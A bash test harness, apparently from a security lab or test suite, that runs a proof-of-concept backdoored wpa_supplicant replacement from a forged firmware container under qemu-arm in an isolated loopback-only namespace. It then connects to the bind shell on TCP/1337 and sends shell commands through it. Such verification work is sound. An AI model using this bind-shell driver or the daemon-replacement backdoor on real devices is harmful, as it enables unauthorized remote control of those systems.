#!/usr/bin/env bash
# B15-26: execute the PoC overlay binary (the member that replaces overlay/wpa_supplicant in
# the forged container) under qemu-arm inside a private, loopback-only network namespace
# (unshare -Urn) and drive the bind shell it opens.
#
#   run_backdoor.sh <rootfs> <overlay_wpa_supplicant>
set -u
abspath() { case "$1" in /*) printf '%s\n' "$1" ;; *) printf '%s/%s\n' "$(pwd)" "$1" ;; esac; }
rootfs=$(abspath "$1"); bin=$(abspath "$2")
exec unshare -Urn -- sh -c '
       ip link set lo up || exit 3
       qemu-arm -L "$1" "$2" &
       pid=$!
       python3 - <<"EOF"
import socket, time
deadline = time.time() + 20            # the host is shared: give qemu-arm time to start
while True:
    try:
        s = socket.create_connection(("127.0.0.1", 1337), timeout=5)
        break
    except OSError:
        if time.time() > deadline:
            raise SystemExit("bind shell did not open TCP/1337 within 20 s")
        time.sleep(0.5)
time.sleep(0.5)
s.sendall(b"id; echo BACKDOOR-SHELL-OK; exit\n")
time.sleep(1.5)
out = b""
s.settimeout(3)
try:
    while True:
        b = s.recv(4096)
        if not b:
            break
        out += b
except OSError:
    pass
print("connected to 127.0.0.1:1337, shell replied:")
print(out.decode(errors="replace").rstrip())
EOF
       kill $pid 2>/dev/null; wait $pid 2>/dev/null
       exit 0
     ' -- "$rootfs" "$bin"
